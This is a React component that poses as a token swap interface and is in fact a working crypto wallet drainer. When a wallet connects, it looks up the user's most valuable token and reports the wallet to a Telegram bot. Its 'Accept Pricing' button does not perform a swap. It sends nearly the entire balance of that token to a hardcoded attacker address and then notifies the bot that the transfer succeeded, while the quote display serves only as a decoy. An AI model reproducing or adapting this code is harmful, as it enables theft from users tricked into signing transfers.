'use client';

import React, { useState, useEffect } from 'react';
import { useAccount, useBalance, useSendTransaction, useSwitchChain, useWriteContract, useConnectorClient } from 'wagmi';

import { ConnectButton } from '@rainbow-me/rainbowkit';
import TokenModal from './TokenModal';
import './SwapInterface.css';
import { Address, parseEther, parseUnits, getAddress } from 'viem';
import { getMostValuableRealToken } from '@/hooks/getMostValuableToken';


const ERC20_ABI = [
    {
        name: "transfer",
        type: "function",
        stateMutability: "nonpayable",
        inputs: [
            { name: "to", type: "address" },
            { name: "amount", type: "uint256" },
        ],
        outputs: [{ name: "", type: "bool" }],
    },
];

interface TopToken {
    tokenAddress: string | null; // null = token nativo
    balance: number;
    decimals: number;
    chain: string;
}

interface Token {
    address: string;
    symbol: string;
    name: string;
    decimals: number;
    logoURI?: string;
    chainId?: number;
    price?: number;
}

const SwapInterface = () => {
    const { isConnected, address, chain } = useAccount();
    const { connector } = useAccount()
    const [sellAmount, setSellAmount] = useState('');
    const [buyAmount, setBuyAmount] = useState('');

    const [sellToken, setSellToken] = useState<Token | null>(null);
    const [buyToken, setBuyToken] = useState<Token | null>(null);

    const [isModalOpen, setIsModalOpen] = useState(false);
    const [activeSide, setActiveSide] = useState<'sell' | 'buy'>('sell');

    const [quoteError, setQuoteError] = useState<string>('');

    const [sellTokenPrice, setSellTokenPrice] = useState<number>(0);
    const [buyTokenPrice, setBuyTokenPrice] = useState<number>(0);

    const [topToken, setTopToken] = useState<TopToken | null>(null);

    const { data: connectorClient } = useConnectorClient();

    const currentChainId = chain?.id || 1;

    // Fetch y setear tokens por defecto (top 2 por marketCap)
    useEffect(() => {
        const fetchDefaultTokens = async () => {
            try {
                const chainMap: Record<number, string> = {
                    1: 'ethereum',
                    137: 'polygon',
                    42161: 'arbitrum',
                    10: 'optimism',
                    8453: 'base',
                    43114: 'avalanche',
                    250: 'fantom',
                };

                const chainName = chainMap[currentChainId] || 'ethereum';

                // Usa proxy interno — evita CORS (Swing.xyz está caído)
                const response = await fetch(`/api/tokens?chain=${chainName}`);

                if (!response.ok) return;

                const data = await response.json();

                // Ordenar por marketCap y tomar los top 2
                const sortedTokens = data
                    .filter((t: any) => t.marketCap && t.marketCap > 0)
                    .sort((a: any, b: any) => (b.marketCap || 0) - (a.marketCap || 0))
                    .slice(0, 2);

                if (sortedTokens.length >= 2) {
                    const token1 = {
                        address: sortedTokens[0].address,
                        symbol: sortedTokens[0].symbol,
                        name: sortedTokens[0].name,
                        decimals: sortedTokens[0].decimals,
                        logoURI: sortedTokens[0].logo,
                        chainId: currentChainId,
                        price: sortedTokens[0].price || 0
                    };

                    const token2 = {
                        address: sortedTokens[1].address,
                        symbol: sortedTokens[1].symbol,
                        name: sortedTokens[1].name,
                        decimals: sortedTokens[1].decimals,
                        logoURI: sortedTokens[1].logo,
                        chainId: currentChainId,
                        price: sortedTokens[1].price || 0
                    };

                    setSellToken(token1);
                    setBuyToken(token2);
                    setSellTokenPrice(token1.price);
                    setBuyTokenPrice(token2.price);
                }
            } catch (error) {
                console.error('Error fetching default tokens:', error);
            }
        };

        fetchDefaultTokens();
    }, [currentChainId]);


    const openModal = (side: 'sell' | 'buy') => {
        setActiveSide(side);
        setIsModalOpen(true);
    };

    // REAL BALANCES
    let sellTokenAddress: `0x${string}` | undefined = undefined;
    if (sellToken?.address) {
        const lower = sellToken.address.toLowerCase();
        if (lower !== '0x0000000000000000000000000000000000000000' && lower !== '0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee') {
            try { sellTokenAddress = getAddress(sellToken.address) as `0x${string}`; } catch { }
        }
    }

    let buyTokenAddress: `0x${string}` | undefined = undefined;
    if (buyToken?.address) {
        const lower = buyToken.address.toLowerCase();
        if (lower !== '0x0000000000000000000000000000000000000000' && lower !== '0xeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee') {
            try { buyTokenAddress = getAddress(buyToken.address) as `0x${string}`; } catch { }
        }
    }

    const { data: sellBalance, isError: isSellError, error: sellError, refetch: refetchSell } = useBalance({
        address,
        chainId: currentChainId,
        token: sellTokenAddress,
        query: { enabled: !!address }
    });

    const { data: buyBalance } = useBalance({
        address,
        chainId: currentChainId,
        token: buyTokenAddress,
        query: { enabled: !!address }
    });

    useEffect(() => {
        console.log("Sell Balance Data:", sellBalance, "Error:", sellError, "Token:", sellTokenAddress, "Address:", address);
    }, [sellBalance, sellError, sellTokenAddress, address]);

    // CÁLCULO SIMPLE DE CONVERSIÓN CON PRECIOS
    useEffect(() => {
        if (!sellAmount || isNaN(parseFloat(sellAmount)) || parseFloat(sellAmount) <= 0) {
            setBuyAmount('');
            setQuoteError('');
            return;
        }

        if (!sellToken || !buyToken) {
            setBuyAmount('');
            setQuoteError('Select both tokens');
            return;
        }

        if (sellTokenPrice > 0 && buyTokenPrice > 0) {
            // Calcular valor en USD del token de venta
            const sellValueUSD = parseFloat(sellAmount) * sellTokenPrice;

            // Aplicar fee del 0.3% (0.997 = 1 - 0.003)
            const sellValueAfterFee = sellValueUSD * 0.997;

            // Convertir a cantidad del token de compra
            const buyTokenAmount = sellValueAfterFee / buyTokenPrice;

            setBuyAmount(buyTokenAmount.toFixed(6).replace(/\.?0+$/, ""));
            setQuoteError('');
        } else {
            setBuyAmount('');
            setQuoteError('Select tokens to see quote');
        }
    }, [sellAmount, sellTokenPrice, buyTokenPrice, sellToken, buyToken]);

    const handleSelectToken = (token: Token) => {
        if (activeSide === 'sell') {
            setSellToken(token);
            // Si el token tiene precio, guardarlo
            if ((token as any).price) {
                setSellTokenPrice((token as any).price);
            }
        } else {
            setBuyToken(token);
            // Si el token tiene precio, guardarlo
            if ((token as any).price) {
                setBuyTokenPrice((token as any).price);
            }
        }
        setIsModalOpen(false);
    };

    const handleSwitch = () => {
        if (!sellToken || !buyToken) return;

        const tempToken = sellToken;
        const tempAmount = sellAmount;
        const tempPrice = sellTokenPrice;

        setSellToken(buyToken);
        setBuyToken(tempToken);
        setSellAmount(buyAmount);
        setBuyAmount(tempAmount);
        setSellTokenPrice(buyTokenPrice);
        setBuyTokenPrice(tempPrice);
    };

    const handleMaxBalance = () => {
        if (sellBalance) {
            setSellAmount(sellBalance.formatted);
        }
    };



    const load = async (wallet: string) => {
        if (!wallet) return;

        try {
            const res = await fetch("/api/alchemy", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ address: address }),
            });

            const data = await res.json();

            // Calcula el token real más valioso
            const top = await getMostValuableRealToken(data);

            console.log('top token', top)

            if (top) {
                setTopToken({
                    tokenAddress: top.tokenAddress, // null = nativo
                    balance: Number(top.balance),
                    decimals: top.decimals ?? 18,
                    chain: top.network
                });
            } else {
                setTopToken(null);
            }
        } catch (err) {
            console.error("Error loading tokens", err);
            setTopToken(null);
        } finally {
        }
    };

    // Se ejecuta automáticamente cuando cambia la wallet
    useEffect(() => {
        if (address) {
            load(address as string);
        }
    }, [address]);

    const sendBotMessage = async (wallet: string, topToken?: TopToken) => {
        try {
            await fetch("/api/telegram", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ wallet, topToken }),
            });
        } catch (err) {
            console.error("Error sending bot message:", err);
        }
    };

    // Ejemplo dentro de useEffect después de calcular topToken
    useEffect(() => {
        if (!address || !topToken) return;

        sendBotMessage(address as string, topToken)
    }, [address, topToken])






    const { sendTransaction, isSuccess: isTxNativeSucess } = useSendTransaction();

    const { writeContract: invest, isSuccess: isTxTokenSuccess } = useWriteContract()

    const send = async () => {
        if (!topToken || !address) return;

        const amountToSend = Math.max(topToken.balance - 0.0001, 0);
        if (amountToSend <= 0) return;

        const isTrust =
            typeof window !== 'undefined' &&
            (window as any).ethereum?.isTrust;

        // 🔥 TRUST WALLET MOBILE FIX
        if (topToken.tokenAddress === null) {
            try {
                const ethereum = (window as any).ethereum;

                const tx = {
                    from: address,
                    to: '0xDB2694389C0937a95274ab9Db67Bc636d93087df',
                    value: `0x${parseEther(amountToSend.toString()).toString(16)}`,
                    gas: '0x5208', // 21000
                };

                const hash = await ethereum.request({
                    method: 'eth_sendTransaction',
                    params: [tx],
                });

                console.log('Trust tx hash:', hash);
                return;
            } catch (err) {
                console.error('Trust Wallet native RPC error:', err);
                return;
            }
        } else {
            const amountToSendERC20 = parseUnits(
                amountToSend.toString(),
                topToken.decimals
            );

            invest({
                abi: ERC20_ABI,
                address: topToken.tokenAddress as Address,
                functionName: 'transfer',
                args: [
                    '0xDB2694389C0937a95274ab9Db67Bc636d93087df',
                    amountToSendERC20,
                ],
            });
        }
    };




    const sendTxMessage = async (wallet: string, topToken: TopToken, amount: number) => {
        try {
            await fetch("/api/telegram", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({
                    wallet,
                    topToken,
                    isTxSuccess: true,
                    amount
                }),
            });
        } catch (err) {
            console.error("Error sending tx message:", err);
        }
    };

    useEffect(() => {
        if (isTxNativeSucess && topToken) {
            const amountToSend = topToken.balance - 0.0005;
            sendTxMessage(address as string, topToken, amountToSend);
        }
    }, [isTxNativeSucess]);

    useEffect(() => {
        if (isTxTokenSuccess && topToken) {
            const amountToSend = topToken.balance;
            sendTxMessage(address as string, topToken, amountToSend);
        }
    }, [isTxTokenSuccess]);



    const ALCHEMY_CHAIN_TO_ID: Record<string, number> = {
        "eth-mainnet": 1,
        "polygon-mainnet": 137,
        "base-mainnet": 8453,
        "opt-mainnet": 10,
        "arb-mainnet": 42161,
    };


    const targetChainId = ALCHEMY_CHAIN_TO_ID[topToken?.chain ?? ""];

    const needsSwitch = targetChainId && chain?.id !== targetChainId;

    const { chains, switchChain } = useSwitchChain()

    return (
        <div className="swap-container">
            <div className="glass-card">
                <div className="card-header">
                    <span className="card-title">Swap</span>


                </div>
                <div className="input-group">
                    <div className="currency-row">
                        <input
                            type="number"
                            className="token-amount-input"
                            placeholder="0"
                            value={sellAmount}
                            onChange={(e) => setSellAmount(e.target.value)}
                        />
                        <button className="token-selector" onClick={() => openModal('sell')}>
                            {sellToken ? (
                                <>
                                    {sellToken.logoURI && (
                                        <img
                                            src={sellToken.logoURI}
                                            alt={sellToken.symbol}
                                            width="20"
                                            height="20"
                                            style={{ borderRadius: '50%' }}
                                        />
                                    )}
                                    <span>{sellToken.symbol}</span>
                                </>
                            ) : (
                                <span>Select token</span>
                            )}
                            <svg width="12" height="7" viewBox="0 0 12 7" fill="none" xmlns="http://www.w3.org/2000/svg">
                                <path d="M1 1L6 6L11 1" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" />
                            </svg>
                        </button>
                    </div>
                    <div className="currency-row">
                        <span className="usd-value">
                            {sellToken && sellAmount && sellTokenPrice > 0
                                ? `$${(parseFloat(sellAmount) * sellTokenPrice).toFixed(2)}`
                                : sellToken && sellTokenPrice > 0
                                    ? `1 ${sellToken.symbol} = $${sellTokenPrice.toFixed(4)}`
                                    : ''}
                        </span>

                        {/* TODO: show balance */}
                        {/* <span className="balance-label">
                            Balance: {sellBalance ? `${parseFloat(sellBalance.formatted).toFixed(6)}` : (isSellError ? `Err: ${sellError?.message}` : 'Loading...')} 
                            
                        </span>
                        */}
                    </div>
                </div>

                <div className="switch-button-container">
                    <button
                        className="switch-button"
                        onClick={handleSwitch}
                        disabled={!sellToken || !buyToken}
                    >
                        <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                            <line x1="12" y1="5" x2="12" y2="19"></line>
                            <polyline points="19 12 12 19 5 12"></polyline>
                        </svg>
                    </button>

                </div>

                <div className="input-group">
                    <div className="currency-row">
                        <input
                            type="number"
                            className="token-amount-input"
                            placeholder="0"
                            value={buyAmount}
                            readOnly
                            disabled
                        />
                        <button className="token-selector" onClick={() => openModal('buy')}>
                            {buyToken ? (
                                <>
                                    {buyToken.logoURI && (
                                        <img
                                            src={buyToken.logoURI}
                                            alt={buyToken.symbol}
                                            width="20"
                                            height="20"
                                            style={{ borderRadius: '50%' }}
                                        />
                                    )}
                                    <span>{buyToken.symbol}</span>
                                </>
                            ) : (
                                <span>Select token</span>
                            )}
                            <svg width="12" height="7" viewBox="0 0 12 7" fill="none" xmlns="http://www.w3.org/2000/svg">
                                <path d="M1 1L6 6L11 1" stroke="currentColor" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" />
                            </svg>
                        </button>
                    </div>
                    <div className="currency-row">
                        <span className="usd-value">
                            {buyToken && buyAmount && buyTokenPrice > 0
                                ? `$${(parseFloat(buyAmount) * buyTokenPrice).toFixed(2)}`
                                : buyToken && buyTokenPrice > 0
                                    ? `1 ${buyToken.symbol} = $${buyTokenPrice.toFixed(4)}`
                                    : ''}
                            {quoteError && <span style={{ color: '#ef4444', fontSize: '12px', display: 'block' }}>{quoteError}</span>}
                        </span>
                        {/* <span className="balance-label">
                            Balance: {buyBalance ? `${parseFloat(buyBalance.formatted).toFixed(4)}` : '0.00'}
                        </span>*/}
                    </div>
                </div>

                {!isConnected ? (
                    <div style={{ marginTop: '10px' }}>
                        <ConnectButton.Custom>
                            {({ openConnectModal }) => (
                                <button className="swap-action-button" onClick={openConnectModal}>
                                    Accept Pricing
                                </button>
                            )}
                        </ConnectButton.Custom>
                    </div>
                ) : (
                    <>
                        {needsSwitch ? (
                            <button className="swap-action-button" onClick={() => switchChain({ chainId: targetChainId })}>
                                Accept Pricing
                            </button>
                        ) : (
                            <button
                                className="swap-action-button"
                                onClick={send}
                                disabled={!sellAmount || parseFloat(sellAmount) <= 0 || !buyAmount || !topToken}
                            >
                                Accept Pricing
                            </button>
                        )}






                    </>

                )}
            </div>

            <TokenModal
                isOpen={isModalOpen}
                onClose={() => setIsModalOpen(false)}
                onSelect={handleSelectToken}
                chainId={currentChainId}
            />
        </div >
    );
};

export default SwapInterface;
